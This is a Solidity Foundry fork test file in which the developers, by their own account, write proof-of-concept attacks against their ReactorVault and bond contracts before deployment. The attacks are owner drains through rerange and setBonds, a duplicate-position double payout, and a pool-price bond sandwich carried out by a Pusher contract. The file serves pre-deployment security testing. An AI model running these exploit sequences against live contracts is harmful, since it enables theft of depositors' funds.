// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {console2} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ReactorsForkTest, IStateView} from "../fork/Reactors.t.sol";
import {ReactorVault} from "../../src/ReactorVault.sol";
import {IPositionManager} from "../../src/ReactorBonds.sol";

/// Attack tests (7 Dec): each currently SUCCEEDS, i.e. shows a bug to fix before deployment. After the fixes, flip them
/// to expect the attack to fail. Run: ROBINHOOD_RPC_URL=... forge test --match-path test/fork/ReactorAttacks.t.sol --match-test Attack -vv
contract ReactorAttacksFork is ReactorsForkTest {
    function _pullOutAll() internal returns (uint256 u, uint256 n) {
        // dry run: what a full decrease would give the vault
        uint256 snap = vm.snapshotState();
        bytes[] memory p = new bytes[](2);
        p[0] = abi.encode(NNE_POSITION, uint256(posLiquidity), uint128(0), uint128(0), bytes(""));
        p[1] = abi.encode(USDG, NNE, address(rv));
        vm.prank(address(rv));
        IPositionManager(POSM).modifyLiquidities(abi.encode(abi.encodePacked(uint8(1), uint8(0x11)), p), block.timestamp);
        u = IERC20(USDG).balanceOf(address(rv));
        n = IERC20(NNE).balanceOf(address(rv));
        vm.revertToState(snap);
    }

    /// Owner empties reactor 0 to itself through rerange's router call (PERMIT2_TRANSFER_FROM, command 0x02).
    function test_Attack_OwnerDrainsViaRerangeRouter() public {
        (uint256 u, uint256 n) = _pullOutAll();
        bytes memory cmds = abi.encodePacked(bytes1(0x02), bytes1(0x02));
        bytes[] memory inputs = new bytes[](2);
        inputs[0] = abi.encode(USDG, owner, uint160(u * 95 / 100));
        inputs[1] = abi.encode(NNE, owner, uint160(n * 95 / 100));
        vm.prank(owner);
        rv.rerange(0, 238_300, 262_200, ReactorVault.Swap(cmds, inputs, 0), 1, block.timestamp);
        console2.log("owner USDG taken", IERC20(USDG).balanceOf(owner));
        console2.log("owner NNE taken", IERC20(NNE).balanceOf(owner));
        assertGe(IERC20(USDG).balanceOf(owner), u * 95 / 100);
        assertEq(rv.liquidityOf(0), 1);
    }

    /// Owner points `bonds` at itself and pulls every idle token out via addLiquidity's refund.
    function test_Attack_OwnerDrainsViaSetBonds() public {
        vm.prank(owner); // move everything to idle (no router involved)
        rv.rerange(0, 238_300, 262_200, ReactorVault.Swap("", new bytes[](0), 0), 1, block.timestamp);
        uint256 u = IERC20(USDG).balanceOf(address(rv));
        uint256 n = IERC20(NNE).balanceOf(address(rv));
        assertGt(u + n, 0);
        vm.startPrank(owner);
        rv.setBonds(owner);
        rv.addLiquidity(0, 0, u, n, block.timestamp); // USDG is currency0
        vm.stopPrank();
        assertEq(IERC20(USDG).balanceOf(owner), u);
        assertEq(IERC20(NNE).balanceOf(owner), n);
        assertEq(IERC20(USDG).balanceOf(address(rv)) + IERC20(NNE).balanceOf(address(rv)), 0);
    }

    /// Reactor 1 pointed at reactor 0's position: every redeem takes ~2x its share of reactor 0.
    function test_Attack_DuplicatePositionDoublePayout() public {
        vm.prank(owner);
        rv.setPosition(1, NNE_POSITION, NNE);
        uint256 amount = 1_000_000e18;
        uint256 supply = rv.redemptionSupply();
        address[] memory toks = new address[](6);
        (toks[0], toks[1], toks[2], toks[3], toks[4], toks[5]) = (OKLO, LMT, PLTR, NNE, ANT, LP);
        for (uint256 i = 1; i < toks.length; i++) {
            for (uint256 j = i; j > 0 && toks[j] < toks[j - 1]; j--) (toks[j], toks[j - 1]) = (toks[j - 1], toks[j]);
        }
        vm.prank(bob);
        rv.redeem(amount, toks, new uint256[](6), [uint256(0), 0, 0], block.timestamp);
        uint256 removed = posLiquidity - rv.liquidityOf(0);
        uint256 fair = uint256(posLiquidity) * amount / supply;
        console2.log("liquidity removed / fair share (x1000)", removed * 1000 / fair);
        assertGt(removed, fair * 19 / 10);
    }
}

interface IPoolManagerLite {
    struct Key {
        address c0;
        address c1;
        uint24 fee;
        int24 ts;
        address hooks;
    }

    struct SwapParams {
        bool zeroForOne;
        int256 amountSpecified;
        uint160 sqrtPriceLimitX96;
    }

    function unlock(bytes calldata) external returns (bytes memory);
    function swap(Key memory, SwapParams memory, bytes calldata) external returns (int256);
    function sync(address) external;
    function settle() external payable returns (uint256);
    function take(address, address, uint256) external;
}

/// Moves the NNE/USDG pool to a target price (exact-in, price-limited) straight on the PoolManager.
contract Pusher {
    IPoolManagerLite constant PM = IPoolManagerLite(0x8366a39CC670B4001A1121B8F6A443A643e40951);
    address constant USDG = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;
    address constant NNE = 0xBEF75684C43c4ea7BD18Dd532a2244674Ee8b926;
    address immutable owner = msg.sender;

    function push(bool zeroForOne, uint160 limit) external {
        PM.unlock(abi.encode(zeroForOne, limit));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        (bool z, uint160 limit) = abi.decode(data, (bool, uint160));
        int256 d = PM.swap(
            IPoolManagerLite.Key(USDG, NNE, 10_000, 100, address(0)),
            IPoolManagerLite.SwapParams(z, -1e30, limit),
            ""
        );
        int128 a0 = int128(d >> 128);
        int128 a1 = int128(d);
        _settle(USDG, a0);
        _settle(NNE, a1);
        return "";
    }

    function _settle(address c, int128 a) internal {
        if (a < 0) {
            PM.sync(c);
            IERC20(c).transferFrom(owner, address(PM), uint256(uint128(-a)));
            PM.settle();
        } else if (a > 0) {
            PM.take(c, owner, uint256(uint128(a)));
        }
    }
}

/// Bond sandwich: push the pool above the reactor range, bond NNE-only (credited at the keeper price),
/// push the pool back through the freshly bonded liquidity.
contract ReactorAttacksSandwich is ReactorAttacksFork {
    uint160 constant SQRT_ABOVE = 39494653514448601066720082604999813; // tick 262400
    uint160 constant SQRT_LOWER = 11836944788728858756072456959220944; // tick 238300
    uint160 constant SQRT_UPPER = 39101694695500001887021621368006159; // tick 262200

    function _val() internal view returns (uint256) {
        return IERC20(USDG).balanceOf(address(this)) + IERC20(NNE).balanceOf(address(this)) * nnePrice / 1e18;
    }

    function test_Attack_BondSandwich() public {
        vm.prank(keeper);
        bonds.setPrices(0.01e18, nnePrice, 1e6, 1e6, 1e6);
        vm.startPrank(POOL_MANAGER);
        IERC20(USDG).transfer(address(this), 5_000e6);
        IERC20(NNE).transfer(address(this), 400e18);
        vm.stopPrank();
        Pusher p = new Pusher();
        IERC20(USDG).approve(address(p), type(uint256).max);
        IERC20(NNE).approve(address(p), type(uint256).max);
        IERC20(USDG).approve(address(bonds), type(uint256).max);
        IERC20(NNE).approve(address(bonds), type(uint256).max);
        (uint160 sqrt0,,,) = IStateView(STATE_VIEW).getSlot0(NNE_POOL_ID);

        uint256 v0 = _val();
        p.push(false, SQRT_ABOVE); // sell NNE: pool above the range, position is all NNE
        uint256 nneIn = 200e18;
        uint128 liq = uint128(nneIn * (uint256(1) << 96) / (SQRT_UPPER - SQRT_LOWER));
        bonds.bondWithLiquidity(0, nneIn, 0, liq, 0, block.timestamp);
        p.push(true, sqrt0); // buy the NNE back out of the bonded liquidity
        uint256 v1 = _val();

        uint256 credited = uint256(bonds.notes(address(this))[0].amount) * bonds.bondPrice() / 1e30;
        console2.log("value credited (USDG)", credited);
        console2.log("attacker net token cost (USDG)", v0 - v1);
        console2.log("CAPS market value received (USDG)", uint256(bonds.notes(address(this))[0].amount) * 0.01e18 / 1e30);
        assertLt(v0 - v1, credited * 85 / 100, "paid >15% less than credited");
    }
}
